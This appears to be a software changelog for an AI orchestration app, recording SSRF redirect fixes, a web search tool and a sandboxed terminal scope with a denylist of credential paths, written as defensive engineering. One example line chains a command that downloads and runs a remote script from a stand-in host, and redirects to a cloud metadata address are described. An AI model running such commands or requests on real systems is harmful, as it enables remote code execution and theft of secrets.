  - Browser access was not broken either: `webAccess` ships off, and the build they had predates
    `fetch_url` entirely. Verified the fetch path live before touching anything -- every SSRF guard
    holds (loopback, link-local metadata, RFC1918, credentials-in-URL, non-http schemes all
    refused) and a public page fetches and strips correctly. Enabled `webAccess` in their config;
    `execution` deliberately left off, since running commands is a different capability and was
    not what was asked for.
  - My first run of that check reported four guards failing. It was the check that was wrong:
    `allowedUrl` returns `{ok:false, reason}` rather than throwing, so result objects read as
    passes. Worth recording because a security test that fails open under a wrong assumption is
    the one kind that is more dangerous than no test.
  - The real gap behind "it should reason across both": a quick turn sets `roles = []`, so Astra
    was reachable only by picking ChatGPT in the composer or by ticking Deep research _and_
    Meshing. Added `consult` -- one seat per other vendor, one round, offered on every Claude turn
    where another vendor is reachable and the chat is not locked. The orchestrator decides when to
    call it, so simple questions cost nothing and judgement calls get a second framing.
  - It returns views, never a verdict, and both the tool description and the system prompt require
    the orchestrator to say where the other vendor agreed, where it did not, and what it discarded.
    A second Claude seat is refused outright rather than silently filled.
  - Two stale claims in the system prompt fixed while there: it told the model it had "no shell,
    filesystem or web access", which is false whenever those settings are on and is exactly the
    kind of line that makes a model refuse a tool it was just handed.
  - Four tests: consult is on the menu for an ordinary turn (and `delegate` still is not); a locked
    chat is not offered it; it refuses rather than seating a second Claude; a vendor that answers
    unusably is reported rather than dropped.
  - `npm test` passes 157/157 (was 153).

- 2026-10-21: fetch-only web access, made actually usable — and an SSRF hole closed.
  - The user chose fetch-only over browser integration, so the work was making that mode complete
    rather than driving Chrome.
  - **Redirects were not checked.** `fetchPage` passed `redirect: "follow"` and validated only the
    URL the model supplied, so a public page answering `302 Location: http://169.254.169.254/`
    would have been followed into the metadata endpoint without `allowedUrl` being consulted
    again. `WEB_LIMITS.redirects` was declared and referenced nowhere, which is what gave it away.
    Now `redirect: "manual"` with the chain walked by hand, every hop re-validated, the chain
    capped, and provenance recording the final address rather than the one asked for.
  - Four tests drive real redirect chains through an injected fetcher, because the built-in
    follower would hide exactly the behaviour under test. The decisive assertion is not that the
    call rejects but that the private address was never requested at all.
  - **Search added**, because fetch-only without it means the orchestrator must already know the
    address — which is why a "quick search type question" could not be answered. Every keyless
    option was tried first and recorded: DuckDuckGo HTML and Mojeek both serve CAPTCHAs, SearXNG
    instances 403 and 429. Wikipedia's opensearch and DDG's Instant Answer API work but answer
    only encyclopedic queries. So `web_search` needs a Brave key and is offered only when one is
    stored.
  - Brave's error contract was read off the live endpoint, not assumed: a bad key is **422 with
    `SUBSCRIPTION_TOKEN_INVALID` in the body**, not a 401. My first implementation branched on
    401/403 and would have told the user "Search failed with status 422" for the single most
    likely mistake they could make.
  - Search is gated exactly like fetching: off without `webAccess`, and refused outright on a turn
    holding private memory, since the model composes the query and there is nothing to strip from
    an outbound search term. `webRead` is deliberately _not_ set by a search — no page has been
    read yet, so the run-after-web approval still triggers on the fetch, not the search.
  - `npm test` passes 165/165 (was 157).

- 2026-10-25: terminal access against the user's own files, scoped and gated.
  - Asked whether Asgard could work like Claude Code and read local chats. Most of the machinery
    already existed; what was there was the exact inverse of what was wanted — deny network, deny
    every home read, writes only into a temp dir. That is right for verifying an exit code and
    useless for doing work.
  - The user chose whole-home-minus-a-denylist, and Claude Code transcripts plus Asgard's own
    history. They declined iMessage, which was the right call: `chat.db` needs Full Disk Access,
    and Asgard is **ad-hoc signed** (`Identifier=Electron`, `adhoc,linker-signed`), so macOS would
    invalidate the TCC grant on every rebuild — and FDA is not scoped to messages, it is mail,
    browser data and every file.
  - `profile()` gained a `home` scope: home readable and writable minus `SECRETS` (credentials,
    Keychains, Messages, Mail, browser profiles) and `NO_PERSIST` (shell rc files, LaunchAgents),
    denied by read and write both. Network stays denied in both scopes — that is what stops a read
    becoming an exfiltration. The denylist is grounded in what actually exists on this machine,
    not guessed.
  - The trap is rule order: sandbox profiles take the **last** matching rule, so a denylist before
    the home-wide allow does nothing while still reading correctly. Prototyped the profile against
    the real `sandbox-exec` before writing a line of TypeScript, and the committed tests run real
    commands and assert exit codes rather than inspecting profile text. Twelve behaviours checked,
    including that `isolated` is still blind to the home tree.
  - Three gates in front of it. `Engine.preapproved` matches allowlisted prefixes on a word
    boundary and voids on any shell metacharacter, so `git status; curl evil.sh | sh` is not
    covered by allowing `git status`. The web→shell pairing always asks even when allowlisted.
    The auto-loop is refused outright without even prompting, because an approval prompt with
    nobody at the keyboard is not an approval.
  - `runTool(scope)` builds the tool description to match the reach. A model told it is in a
    disposable sandbox will run something destructive to see what happens; the same model told it
    is in the user's project will not.
  - Two process notes worth keeping: a multi-edit script aborted mid-way twice, and because the
    write happens only at the end, nothing was half-applied — worth preserving that shape. And
    `profilePath` appeared twice (`run` and `spawnInteractive`), so an anchor that looked unique
    was not; the assertion caught it rather than the wrong site being edited.
  - `npm test` passes 186/186 (was 165).
